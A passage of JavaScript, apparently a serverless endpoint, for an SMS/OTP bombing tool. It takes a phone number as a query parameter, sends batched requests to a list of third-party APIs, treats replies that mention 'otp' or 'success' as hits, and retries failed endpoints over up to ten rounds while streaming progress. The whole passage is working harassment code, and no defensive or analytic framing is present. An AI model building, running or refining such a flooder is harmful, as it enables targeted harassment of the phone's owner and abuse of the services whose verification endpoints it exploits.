  if (!body) {
    return { ok: false, reason: "Empty body (2xx)" };
  }
  if ((ct || "").includes("text/html") && !/otp|success/i.test(low)) {
    return { ok: false, reason: "HTML page (not API)" };
  }
  if (/"success"\s*:\s*false/i.test(body) || /"status"\s*:\s*false/i.test(body) || /"ok"\s*:\s*false/i.test(body)) {
    return { ok: false, reason: "Soft fail (success:false)" };
  }
  if (/"(error|err|message)"\s*:\s*"/i.test(body) && /invalid|not valid|failed|error|denied|expired|missing|required/i.test(low)) {
    return { ok: false, reason: "Soft fail (error message)" };
  }
  if (/^(invalid|error|failed|unauthorized|forbidden)/i.test(body)) {
    return { ok: false, reason: "Soft fail (" + body.slice(0, 40) + ")" };
  }
  return { ok: true };
}

async function call(cfg) {
  const t0 = Date.now();
  const opts = { method: cfg.method || "GET", headers: cfg.headers || {}, signal: AbortSignal.timeout(T) };
  if (cfg.body !== undefined && cfg.method !== "GET" && cfg.method !== "HEAD") opts.body = cfg.body;
  const r = await fetch(cfg.url, opts);
  const ms = Date.now() - t0;
  const txt = await r.text();
  const ct = r.headers.get("content-type") || "";
  const verdict = analyzeResponse(r.status, txt, ct);

  if (!verdict.ok) {
    const e = new Error(verdict.reason);
    e.httpStatus = r.status;
    e.durationMs = ms;
    e.responseBody = txt.slice(0, 2000);
    throw e;
  }

  return {
    httpStatus: r.status,
    durationMs: ms,
    responseBody: txt.slice(0, 2000),
  };
}

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

export const onRequest = async ({ request }) => {
  if (request.method === "OPTIONS") return new Response(null, { status: 204, headers: CORS });

  const url = new URL(request.url);
  const raw = (url.searchParams.get("num") || url.searchParams.get("phone") || "").trim();
  if (!raw) return new Response("Missing ?num=<number>", { status: 400, headers: CORS });
  const num = raw.replace(/[\s()-]/g, "");
  if (!/^\+?\d{7,15}$/.test(num)) return new Response("Invalid phone number", { status: 400, headers: CORS });

  let delay = parseInt(url.searchParams.get("delay") || String(BATCH_DELAY_MS), 10);
  if (!Number.isFinite(delay) || delay < 0) delay = BATCH_DELAY_MS;
  if (delay > 5000) delay = 5000;

  let rounds = parseInt(url.searchParams.get("rounds") || "1", 10);
  if (!Number.isFinite(rounds) || rounds < 1) rounds = 1;
  if (rounds > 10) rounds = 10;

  const allApis = targets(num);
  const encoder = new TextEncoder();
  const t0 = Date.now();

  const stream = new ReadableStream({
    async start(controller) {
      const send = (obj) => controller.enqueue(encoder.encode(`data: ${JSON.stringify(obj)}\n\n`));

      send({ event: "start", total: allApis.length, delay, rounds });

      const succeeded = new Map();
      const failedFinal = [];
      let pending = allApis.slice();

      for (let round = 1; round <= rounds && pending.length > 0; round++) {
        send({ event: "round_start", round, total: rounds, attemptCount: pending.length });
        const stillFailing = [];

        for (let i = 0; i < pending.length; i += BATCH_SIZE) {
          const batch = pending.slice(i, i + BATCH_SIZE);

          batch.forEach((cfg, j) => {
            send({
              event: "request_start",
              round,
              index: i + j + 1,
              total: pending.length,
              api: cfg.name,
            });
          });

          const settled = await Promise.allSettled(batch.map(call));

          settled.forEach((o, j) => {
            const cfg = batch[j];
            const { base, endpoint } = splitUrl(cfg.url);

            if (o.status === "fulfilled") {
              const entry = {
                api: cfg.name, type: cfg.type, method: cfg.method,
                base, endpoint, url: cfg.url,
                httpStatus: o.value.httpStatus,
                durationMs: o.value.durationMs,
                response: o.value.responseBody,
                round,
              };
              if (!succeeded.has(cfg.name + "|" + cfg.url)) {
                succeeded.set(cfg.name + "|" + cfg.url, entry);
              }
              send({ event: "result", status: "success", ...entry });
            } else {
              const r = o.reason;
              const isT = r?.name === "TimeoutError" || r?.name === "AbortError";
              stillFailing.push(cfg);
              send({
                event: "result", status: "failed",
                api: cfg.name, type: cfg.type, method: cfg.method,
                base, endpoint, url: cfg.url,
                httpStatus: r?.httpStatus ?? null,
                error: isT ? `Timeout ${T}ms` : (r?.message || "Unknown"),
                response: r?.responseBody || "",
                round,
              });
            }
          });

          const isLastBatch = i + BATCH_SIZE >= pending.length;
          const isLastRound = round === rounds;
          if (delay > 0 && !(isLastBatch && isLastRound)) {
            send({ event: "gap", ms: delay, round });
            await sleep(delay);
          }
        }

        pending = stillFailing;
        send({ event: "round_done", round, remaining: pending.length });
      }

      for (const cfg of pending) {
        const { base, endpoint } = splitUrl(cfg.url);
        failedFinal.push({
          api: cfg.name, type: cfg.type, method: cfg.method,
          base, endpoint, url: cfg.url,
        });
      }

      send({
        event: "done",
        summary: {
          total: allApis.length,
          fulfilled: succeeded.size,
          rejected: failedFinal.length,
          rounds, delay,
          totalDurationMs: Date.now() - t0,
        },
        succeededApis: Array.from(succeeded.values()),
        failedApis: failedFinal,
      });

      controller.close();
    },
  });

  return new Response(stream, {
    headers: {
      "Content-Type": "text/event-stream",
      "Cache-Control": "no-cache",
      "Connection": "keep-alive",
      ...CORS,
    },
  });
};
